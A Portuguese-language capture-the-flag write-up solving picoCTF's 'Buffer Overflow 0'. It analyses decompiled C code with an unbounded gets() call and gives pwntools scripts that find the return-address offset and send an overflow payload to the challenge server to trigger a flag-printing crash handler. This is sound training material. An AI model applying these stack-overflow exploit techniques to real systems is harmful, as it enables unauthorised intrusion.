# Write-up: Buffer Overflow 0 (picoCTF)

## Introdução

Este é o write-up do desafio de pwn Buffer Overflow 0, disponível na academy do picoCTF.

## Análise com o Ghidra

O primeiro passo foi abrir o binário no Ghidra, onde encontrei o seguinte trecho na função `main`:

```c
char local_7c [100];
__gid_t local_18;
FILE *local_14;
undefined1 *local_10;

local_10 = &param_1;
local_14 = fopen("flag.txt","r");
if (local_14 == (FILE *)0x0) {
  printf("%s %s","Please create 'flag.txt' in this directory with your","own debugging flag.\n");
  /* WARNING: Subroutine does not return */
  exit(0);
}
fgets(flag,0x40,local_14);
signal(0xb,sigsegv_handler);
local_18 = getegid();
setresgid(local_18,local_18,local_18);
printf("Input: ");
fflush(_stdout);
gets(local_7c);
vuln(local_7c);
puts("The program will exit now");
return 0;
```

Duas coisas nessa função importam mais do que parecem à primeira vista. A primeira é óbvia: `gets(local_7c)` lê a entrada sem nenhum limite de tamanho, apesar de `local_7c` ser um buffer de só 100 bytes — a brecha clássica de buffer overflow.

A segunda é a linha `signal(0xb, sigsegv_handler)`, logo no começo. `0xb` é o número do sinal SIGSEGV, e essa chamada registra `sigsegv_handler` como a função que o programa executa caso sofra uma falha de segmentação. É essa a peça que faz o desafio funcionar: a flag já foi lida do arquivo `flag.txt` para a variável `flag` (via `fgets`), antes mesmo do `gets()` ser chamado. Então, quando o overflow em `local_7c` for grande o suficiente para corromper o endereço de retorno na pilha e o programa tentar retornar para um endereço inválido, ele não morre com um "Segmentation fault" qualquer — o handler registrado é chamado pelo sistema operacional, e é dentro dele que a flag é impressa.

Ou seja, diferente dos desafios seguintes (BO1 em diante), aqui não preciso desviar a execução para nenhuma função específica como `win()`. O objetivo é só garantir que o programa quebre do jeito certo: estourar a pilha o suficiente para que o retorno de `vuln()` caia num endereço inválido e dispare o SIGSEGV.

## Testando localmente

Para verificar se a entrada do programa usava `fgets` ou `gets`, dei permissão de execução ao binário `vuln` e o executei no terminal. Como a mensagem "Input:" apareceu na tela, confirmei que a função usada era `gets()`.

## Descobrindo o offset com padrão cíclico

Em vez de chutar quantos bytes seriam necessários, rodei o binário localmente e usei o gerador de padrão cíclico do pwntools para achar exatamente a partir de qual byte o endereço de retorno é corrompido:

```python
#!/usr/bin/env python3
from pwn import *

p = process('./vuln')

payload = cyclic(200)  # padrão cíclico maior que o buffer de 100 bytes
p.sendline(payload)
p.wait()

core = p.corefile
offset = cyclic_find(core.fault_addr)
log.info(f"Offset até o endereço de retorno: {offset}")
```

O `cyclic_find` pega o valor que ficou gravado no endereço de retorno corrompido (visível no core dump gerado pelo crash) e me diz em qual posição do padrão cíclico ele aparece — esse número é o offset exato, sem depender de tentativa e erro.

## Script de exploração

Com o offset confirmado, montei o exploit contra o servidor remoto. Como o único objetivo aqui é causar o crash (e não redirecionar a execução para um endereço específico), qualquer valor nos 8 bytes que sobrescrevem o endereço de retorno já é suficiente:

```python
#!/usr/bin/env python3
from pwn import *

OFFSET = offset_encontrado  # o valor que o cyclic_find retornou no passo anterior

p = remote('chatelaine.cylabacademy.net', 35071)  # conexão remota com o binário

payload = b'A' * OFFSET   # preenche o buffer e as variáveis locais até o endereço de retorno
payload += b'B' * 8       # corrompe o endereço de retorno; não precisa ser válido, só precisa ser inválido o bastante para gerar o SIGSEGV

p.sendline(payload)          # envia o payload para o programa

print(p.recvall().decode())  # recvall lê e exibe todos os bytes retornados, e decode deixa a saída em formato legível
```

## Execução e resultado

Executei o script com Python 3 e obtive a flag. O endereço de retorno corrompido fez o programa tentar executar em um endereço inválido, o SIGSEGV foi disparado, o `sigsegv_handler` registrado entrou em ação e imprimiu a flag que já estava em memória. (O endereço IP e a porta utilizados foram gerados aleatoriamente pela plataforma.)
